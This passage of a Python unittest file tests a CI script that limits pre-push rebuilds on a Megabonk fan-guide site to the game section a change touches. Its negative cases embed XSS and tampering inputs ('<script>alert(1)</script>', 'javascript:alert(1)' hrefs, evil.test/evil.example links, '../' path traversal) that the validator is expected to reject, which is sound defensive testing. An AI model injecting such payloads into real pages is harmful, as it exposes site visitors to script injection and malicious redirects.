        changed = ['config/sentinel.json', 'pokebonk/index.html']
        scoped = S.expand_registry(
            changed,
            lambda p: old_s if p == 'config/sentinel.json' else None,
            lambda p: new_s if p == 'config/sentinel.json' else None,
        )
        self.assertEqual(S.touched_games(scoped), {'watch-config', 'pokebonk'})
        kept, _ = S.select_steps(scoped, fake_steps())
        n = names(kept)
        self.assertIn('Rebuild PokeBonk from versioned source', n)
        self.assertNotIn('Rebuild PokeRogue decision guides', n)

    def test_invalid_watch_config_or_other_configs_force_full(self):
        old_s = self._sentinel([{'id': 'a', 'type': 'json'}])
        # 未经 expand_registry 校验的原始路径不放行
        self.assertIsNone(S.owner_of('config/sentinel.json'))
        self.assertIsNone(S.owner_of('config/competitor-watch.json'))
        self.assertIsNone(S.owner_of('config/site-contact.json'))
        # 损坏 JSON / 空 sources / 缺少必填字段 → 强制全量
        for bad in (
            '{broken',
            '[]',
            self._sentinel([]),
            self._sentinel([{'id': '', 'type': 'json'}]),
            self._sentinel([{'id': 'a'}]),
        ):
            out = S.expand_registry(['config/sentinel.json'], lambda p: old_s, lambda p: bad)
            self.assertEqual(out, ['config/sentinel.json'], bad)
            self.assertIsNone(S.touched_games(out), bad)
        # 禁止任意专区在 GAMES 中声明 watch-config/ 目录
        self.assertFalse(S._validate_game_spec('watch-config', {
            'dirs': ['watch-config/'],
            'files': ['data/watch-config-'],
            'scripts': ['build_watch_config.py'],
        }))


class GamesIndexGroupsAndHtmlScopedTests(unittest.TestCase):
    """新增/更新单专区时 data/games-index-groups.json 与 games/index.html 按条目归属缩范围，任何越界回退全量（2026-12-29）。"""

    @staticmethod
    def _groups_json(groups, note='grouping note'):
        import json
        return json.dumps({'_note': note, 'groups': groups}, ensure_ascii=False)

    @staticmethod
    def _games_html(count, grid_a, grid_b, title='All Games Covered on Megabonk.org', intro_a='Intro A'):
        return (
            f'<!doctype html><html lang="en"><head><title>{title}</title></head><body class="games-index">'
            f'<main id="main"><header><h1>Games covered on Megabonk.org</h1>'
            f'<p class="lead">Megabonk.org is an independent guide site. Besides Megabonk itself, '
            f'it has start pages for {count} related games. Each card opens that game&#x27;s own start page on this site.</p>'
            f'</header><section id="survivors-roguelike"><h2>Survivors</h2><p class="group-intro">{intro_a}</p>'
            f'<div class="games-grid">{grid_a}</div></section>'
            f'<section id="action-survival"><h2>Action</h2><p class="group-intro">Intro B</p>'
            f'<div class="games-grid">{grid_b}</div></section></main></body></html>'
        )

    @staticmethod
    def _card(slug, extra_links=''):
        return (
            f'<article class="game-card" data-game="{slug}" id="game-{slug}">'
            f'<a class="game-card-main" href="/{slug}/">'
            f'<img src="/assets/game-discovery/{slug}-320.webp" '
            f'srcset="/assets/game-discovery/{slug}-320.webp 320w, /assets/game-discovery/{slug}-480.webp 480w">'
            f'<div><h3>{slug}</h3><p>Desc</p><span>Guides →</span></div></a>{extra_links}</article>'
        )

    def test_games_index_groups_positive_and_negative(self):
        base_groups = [
            {'id': 'survivors-roguelike', 'title': 'Survivors', 'intro': 'Intro A', 'ids': ['brotato', 'korridor']},
            {'id': 'action-survival', 'title': 'Action', 'intro': 'Intro B', 'ids': ['dead-by-daylight']},
        ]
        old = self._groups_json(base_groups)
        # 正例 1：在既有分组追加单专区
        new_add = self._groups_json([
            base_groups[0],
            {'id': 'action-survival', 'title': 'Action', 'intro': 'Intro B', 'ids': ['dead-by-daylight', 'meme-defense']},
        ])
        out = S.expand_registry(['data/games-index-groups.json'], lambda p: old, lambda p: new_add)
        self.assertEqual(S.touched_games(out), {'meme-defense'})
        steps = fake_steps() + [step('Rebuild Meme Defense guides', 'python scripts/build_meme_defense.py')]
        kept, note = S.select_steps(out, steps)
        self.assertIn('Rebuild Meme Defense guides', names(kept))
        self.assertIn('Build and verify game-scoped discovery', names(kept))
        self.assertNotIn('Rebuild PokeBonk from versioned source', names(kept))
        self.assertIn('meme-defense', note)

        # 正例 2：单专区跨已有分组移动仍归属该单专区
        moved = self._groups_json([
            {'id': 'survivors-roguelike', 'title': 'Survivors', 'intro': 'Intro A', 'ids': ['brotato']},
            {'id': 'action-survival', 'title': 'Action', 'intro': 'Intro B', 'ids': ['dead-by-daylight', 'korridor']},
        ])
        self.assertEqual(
            S.touched_games(S.expand_registry(['data/games-index-groups.json'], lambda p: old, lambda p: moved)),
            {'korridor'},
        )

        # 反例：修改 _note / 分组标题 / 新增分组 / 跨组重复 id / 纯重排 / 损坏 JSON → 全部回退全量
        for bad in (
            self._groups_json(base_groups, note='changed note'),
            self._groups_json([
                {'id': 'survivors-roguelike', 'title': 'Renamed', 'intro': 'Intro A', 'ids': ['brotato', 'korridor']},
                base_groups[1],
            ]),
            self._groups_json(base_groups + [{'id': 'extra', 'title': 'Extra', 'intro': 'X', 'ids': ['meme-defense']}]),
            self._groups_json([
                base_groups[0],
                {'id': 'action-survival', 'title': 'Action', 'intro': 'Intro B', 'ids': ['dead-by-daylight', 'brotato']},
            ]),
            self._groups_json([
                {'id': 'survivors-roguelike', 'title': 'Survivors', 'intro': 'Intro A', 'ids': ['korridor', 'brotato']},
                base_groups[1],
            ]),
            '{broken',
        ):
            self.assertEqual(
                S.expand_registry(['data/games-index-groups.json'], lambda p: old, lambda p: bad),
                ['data/games-index-groups.json'],
                bad[:80],
            )

        # 反例：非专区 slug（如未登记的 vampire-survivors） → touched_games 返回 None 强制全量
        unknown_slug = self._groups_json([
            {'id': 'survivors-roguelike', 'title': 'Survivors', 'intro': 'Intro A',
             'ids': ['brotato', 'korridor', 'vampire-survivors']},
            base_groups[1],
        ])
        self.assertIsNone(
            S.touched_games(S.expand_registry(['data/games-index-groups.json'], lambda p: old, lambda p: unknown_slug))
        )

        # 反例：禁止任意专区在 GAMES['files'] 中声称拥有 data/games-index-groups
        self.assertFalse(S._validate_game_spec('nova-quest', {
            'dirs': ['nova-quest/'],
            'files': ['data/games-index-groups'],
            'scripts': ['build_nova_quest.py'],
        }))

    def test_games_index_html_positive_and_negative(self):
        c_brotato = self._card('brotato')
        c_pokerogue = self._card(
            'pokerogue',
            '<div class=game-card-tasks><a href="/pokerogue/dark-deal/">Dark Deal</a></div>',
        )
        c_dbd = self._card('dead-by-daylight')
        c_meme = self._card('meme-defense')
        old_html = self._games_html(3, c_brotato + c_pokerogue, c_dbd)
        new_html = self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_meme)

        # 正例 1：追加单专区卡片并同步递增 lead 计数
        out = S.expand_registry(['games/index.html'], lambda p: old_html, lambda p: new_html)
        self.assertEqual(S.touched_games(out), {'meme-defense'})

        # 正例 2：更新带同专区子链接的任务卡片
        upd_pokerogue = self._card(
            'pokerogue',
            '<div class=game-card-tasks><a href="/pokerogue/dark-deal/">Dark Deal</a>'
            '<a href="/pokerogue/trash-to-treasure/">Trash</a></div>',
        )
        upd_html = self._games_html(3, c_brotato + upd_pokerogue, c_dbd)
        self.assertEqual(
            S.touched_games(S.expand_registry(['games/index.html'], lambda p: old_html, lambda p: upd_html)),
            {'pokerogue'},
        )

        # 反例：lead 计数与实际卡片数不符
        bad_count = self._games_html(99, c_brotato + c_pokerogue, c_dbd + c_meme)
        self.assertEqual(S.expand_registry(['games/index.html'], lambda p: old_html, lambda p: bad_count), ['games/index.html'])

        # 反例：改动 <title> 或分组文案
        bad_title = self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_meme, title='Tampered')
        self.assertEqual(S.expand_registry(['games/index.html'], lambda p: old_html, lambda p: bad_title), ['games/index.html'])
        bad_intro = self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_meme, intro_a='Changed intro')
        self.assertEqual(S.expand_registry(['games/index.html'], lambda p: old_html, lambda p: bad_intro), ['games/index.html'])

        # 反例：卡片夹带脚本 / 外域 href / 跨专区 href / 跨专区图片 / 多余标签 / 重复卡片 / 纯重排
        bad_cases = [
            self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_meme.replace('</h3>', '</h3><script>x()</script>')),
            self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_meme.replace('/meme-defense/', 'https://evil.test/')),
            self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_meme.replace('/meme-defense/', '/brotato/')),
            self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_meme.replace('meme-defense-480.webp', 'brotato-480.webp')),
            self._games_html(4, c_brotato + c_pokerogue, c_dbd + '<div>extra</div>' + c_meme),
            self._games_html(4, c_brotato + c_pokerogue, c_dbd + c_brotato),
            self._games_html(3, c_pokerogue + c_brotato, c_dbd),
        ]
        for idx, bad_html in enumerate(bad_cases):
            self.assertEqual(
                S.expand_registry(['games/index.html'], lambda p: old_html, lambda p: bad_html),
                ['games/index.html'],
                f'bad_case[{idx}]',
            )

    def test_end_to_end_new_game_with_groups_and_games_index(self):
        src_old = (ROOT / 'scripts/prepush_scope.py').read_text(encoding='utf-8')
        old_entry = (
            "    'meme-defense': {'dirs': ['meme-defense/', 'assets/meme-defense/'], "
            "'files': ['data/meme-defense-', 'tests/test_meme_defense_codes.py'], 'scripts': ['build_meme_defense.py']},\n"
        )
        new_entry = old_entry + (
            "    'nova-quest': {'dirs': ['nova-quest/', 'assets/nova-quest/'], "
            "'files': ['data/nova-quest-'], 'scripts': ['build_nova_quest.py']},\n"
        )
        self.assertIn(old_entry, src_old)
        src_new = src_old.replace(old_entry, new_entry, 1)

        old_groups = self._groups_json([
            {'id': 'action-survival', 'title': 'Action', 'intro': 'Intro', 'ids': ['meme-defense']},
        ])
        new_groups = self._groups_json([
            {'id': 'action-survival', 'title': 'Action', 'intro': 'Intro', 'ids': ['meme-defense', 'nova-quest']},
        ])
        c_meme = self._card('meme-defense')
        c_nova = self._card('nova-quest')
        old_ghtml = self._games_html(1, '', c_meme)
        new_ghtml = self._games_html(2, '', c_meme + c_nova)

        files_old = {
            'scripts/prepush_scope.py': src_old,
            'data/games-index-groups.json': old_groups,
            'games/index.html': old_ghtml,
        }
        files_new = {
            'scripts/prepush_scope.py': src_new,
            'data/games-index-groups.json': new_groups,
            'games/index.html': new_ghtml,
        }
        changed = [
            'scripts/prepush_scope.py',
            'data/games-index-groups.json',
            'games/index.html',
            'nova-quest/index.html',
            'assets/game-discovery/nova-quest-320.webp',
        ]
        gmap = S.effective_games(changed, files_old.get, files_new.get)
        scoped = S.expand_registry(changed, files_old.get, files_new.get, games=gmap)
        self.assertEqual(S.touched_games(scoped, games=gmap), {'nova-quest'})
        steps = fake_steps() + [step('Rebuild Nova Quest guides', 'python scripts/build_nova_quest.py')]
        kept, note = S.select_steps(scoped, steps, games=gmap)
        self.assertIn('Rebuild Nova Quest guides', names(kept))
        self.assertIn('Build and verify game-scoped discovery', names(kept))
        self.assertNotIn('Rebuild PokeBonk from versioned source', names(kept))
        self.assertIn('nova-quest', note)


class RootHomeFooterScopeTests(unittest.TestCase):
    """根 index.html 仅合法调整页脚 <div class="related-sites">（≤3 条 https 外链）时走 root-home 快通路。"""

    def test_real_index_footer_swap_skips_unrelated_game_rebuilds(self):
        import check_scope as C
        import prepush_ci

        cur_html = (ROOT / 'index.html').read_text(encoding='utf-8')
        old_line = '<div class="related-sites">Related Sites: <a href="https://heartopia.life/" target="_blank" rel="noopener">heartopia</a> · <a href="https://calamityroblox.org/" target="_blank" rel="noopener">CALAMITY Roblox Wiki</a></div>'
        new_line = '<div class="related-sites">Related Sites: <a href="https://heartopia.life/" target="_blank" rel="noopener">heartopia</a> · <a href="https://example.org/" target="_blank" rel="noopener">Example Guide</a></div>'
        self.assertIn(old_line, cur_html)
        new_html = cur_html.replace(old_line, new_line, 1)

        scoped = S.expand_registry(['index.html'], lambda p: cur_html, lambda p: new_html)
        self.assertEqual(scoped, ['root-home/'])
        self.assertEqual(S.touched_games(scoped), {'root-home'})
        self.assertTrue(C.file_in_scope('index.html', {'root-home'}))
        self.assertFalse(C.file_in_scope('pokebonk/index.html', {'root-home'}))

        wf_text = (ROOT / '.github/workflows/validate-integrations.yml').read_text(encoding='utf-8')
        _, real_steps = prepush_ci.parse_workflow_yaml_stdlib(wf_text)
        kept, note = S.select_steps(scoped, real_steps)
        # 跳过 50+ 个独立游戏专区 Rebuild，但保留全部全局共享校验步骤
        self.assertLess(len(kept), 20)
        self.assertIn('root-home', note)
        kept_names = names(kept)
        self.assertIn('Build and verify game-scoped discovery', kept_names)
        self.assertIn('Verify clean URLs and matching sitemap and page inventories', kept_names)
        self.assertIn('Compare integration expectations with previous Git revision', kept_names)
        self.assertNotIn('Rebuild PokeBonk from versioned source', kept_names)
        self.assertNotIn('Rebuild Baseball Duels guides', kept_names)

    def test_unsafe_or_overlimit_footer_edits_force_full(self):
        cur_html = (ROOT / 'index.html').read_text(encoding='utf-8')
        old_line = '<div class="related-sites">Related Sites: <a href="https://heartopia.life/" target="_blank" rel="noopener">heartopia</a> · <a href="https://calamityroblox.org/" target="_blank" rel="noopener">CALAMITY Roblox Wiki</a></div>'
        bad_cases = [
            # 超过 3 条白帽上限
            '<div class="related-sites">Related Sites: <a href="https://a.com/" target="_blank" rel="noopener">A</a> · <a href="https://b.com/" target="_blank" rel="noopener">B</a> · <a href="https://c.com/" target="_blank" rel="noopener">C</a> · <a href="https://d.com/" target="_blank" rel="noopener">D</a></div>',
            # 非 https 或危险协议
            '<div class="related-sites">Related Sites: <a href="http://insecure.com/" target="_blank" rel="noopener">A</a></div>',
            '<div class="related-sites">Related Sites: <a href="javascript:alert(1)" target="_blank" rel="noopener">A</a></div>',
            # 注入脚本或事件处理器
            '<div class="related-sites">Related Sites: <a href="https://a.com/" target="_blank" rel="noopener">A</a><script>alert(1)</script></div>',
            # 重复域名
            '<div class="related-sites">Related Sites: <a href="https://a.com/" target="_blank" rel="noopener">A1</a> · <a href="https://a.com/x" target="_blank" rel="noopener">A2</a></div>',
        ]
        for bad_line in bad_cases:
            bad_html = cur_html.replace(old_line, bad_line, 1)
            self.assertEqual(S.expand_registry(['index.html'], lambda p: cur_html, lambda p: bad_html), ['index.html'])
        # 改动页脚以外任意字符也必须回退全量
        body_changed = cur_html.replace('Unofficial fan site for Megabonk.', 'Unofficial fan site for Megabonk!', 1)
        self.assertEqual(S.expand_registry(['index.html'], lambda p: cur_html, lambda p: body_changed), ['index.html'])


class HreflangFastPathTests(unittest.TestCase):
    def test_reciprocal_hreflang_only_on_english_guide_routes_to_tr_scope(self):
        import prepush_ci

        rel = 'guides/builds/fox-best-build.html'
        old_html = (
            '<!DOCTYPE html><html lang="en"><head>\n'
            '  <title>Best Fox Build</title>\n'
            '  <link rel="canonical" href="https://megabonk.org/guides/builds/fox-best-build"/>\n'
            '</head><body><h1>Fox</h1></body></html>\n'
        )
        new_html = old_html.replace(
            '<link rel="canonical" href="https://megabonk.org/guides/builds/fox-best-build"/>',
            '<link rel="canonical" href="https://megabonk.org/guides/builds/fox-best-build"/>\n'
            '  <link rel="alternate" hreflang="en" href="https://megabonk.org/guides/builds/fox-best-build" />\n'
            '  <link rel="alternate" hreflang="tr" href="https://megabonk.org/tr/guides/builds/fox-best-build/" />\n'
            '  <link rel="alternate" hreflang="x-default" href="https://megabonk.org/guides/builds/fox-best-build" />',
            1,
        )
        scoped = S.expand_registry(
            [rel, 'tr/guides/builds/fox-best-build/index.html'],
            lambda p: old_html if p == rel else '',
            lambda p: new_html if p == rel else '',
        )
        self.assertEqual(scoped, ['tr/guides/builds/fox-best-build/', 'tr/guides/builds/fox-best-build/index.html'])
        self.assertEqual(S.touched_games(scoped), {'tr'})

        wf_text = (ROOT / '.github/workflows/validate-integrations.yml').read_text(encoding='utf-8')
        _, real_steps = prepush_ci.parse_workflow_yaml_stdlib(wf_text)
        kept, note = S.select_steps(scoped, real_steps)
        self.assertIn('改动仅属于专区 tr', note)
        kept_names = names(kept)
        self.assertIn('Rebuild Turkish (/tr/) guides', kept_names)
        self.assertIn('Verify clean URLs and matching sitemap and page inventories', kept_names)
        self.assertIn('Compare integration expectations with previous Git revision', kept_names)
        self.assertNotIn('Rebuild PokeBonk from versioned source', kept_names)

    def test_non_hreflang_or_unsafe_edits_on_english_guide_force_full(self):
        rel = 'guides/builds/fox-best-build.html'
        old_html = (
            '<!DOCTYPE html><html lang="en"><head>\n'
            '  <title>Best Fox Build</title>\n'
            '  <link rel="canonical" href="https://megabonk.org/guides/builds/fox-best-build"/>\n'
            '</head><body><h1>Fox</h1></body></html>\n'
        )
        valid_tr = '  <link rel="alternate" hreflang="tr" href="https://megabonk.org/tr/guides/builds/fox-best-build/" />\n'
        bad_variants = [
            # 顺手修改 title（TDK 保护）
            old_html.replace('<title>Best Fox Build</title>', '<title>Best Fox Build 2027</title>\n' + valid_tr),
            # 顺手修改正文 body
            old_html.replace('</head>', valid_tr + '</head>').replace('<h1>Fox</h1>', '<h1>Fox!</h1>'),
            # 注入 script
            old_html.replace('</head>', valid_tr + '<script>alert(1)</script>\n</head>'),
            # 指向站外域名
            old_html.replace('</head>', '  <link rel="alternate" hreflang="tr" href="https://evil.example/tr/x/" />\n</head>'),
            # 指向未登记目录
            old_html.replace('</head>', '  <link rel="alternate" hreflang="fr" href="https://megabonk.org/fr/guides/fox/" />\n</head>'),
            # 带 .html 后缀
            old_html.replace('</head>', '  <link rel="alternate" hreflang="tr" href="https://megabonk.org/tr/guides/builds/fox.html" />\n</head>'),
            # 仅加本页自链不含任何已登记目标专区
            old_html.replace('</head>', '  <link rel="alternate" hreflang="en" href="https://megabonk.org/guides/builds/fox-best-build" />\n</head>'),
            # 路径穿越
            old_html.replace('</head>', '  <link rel="alternate" hreflang="tr" href="https://megabonk.org/tr/../guides/x/" />\n</head>'),
        ]
        for idx, bad_html in enumerate(bad_variants):
            with self.subTest(case=idx):
                scoped = S.expand_registry([rel], lambda p: old_html, lambda p: bad_html)
                self.assertEqual(scoped, [rel])


if __name__ == '__main__':
    unittest.main()
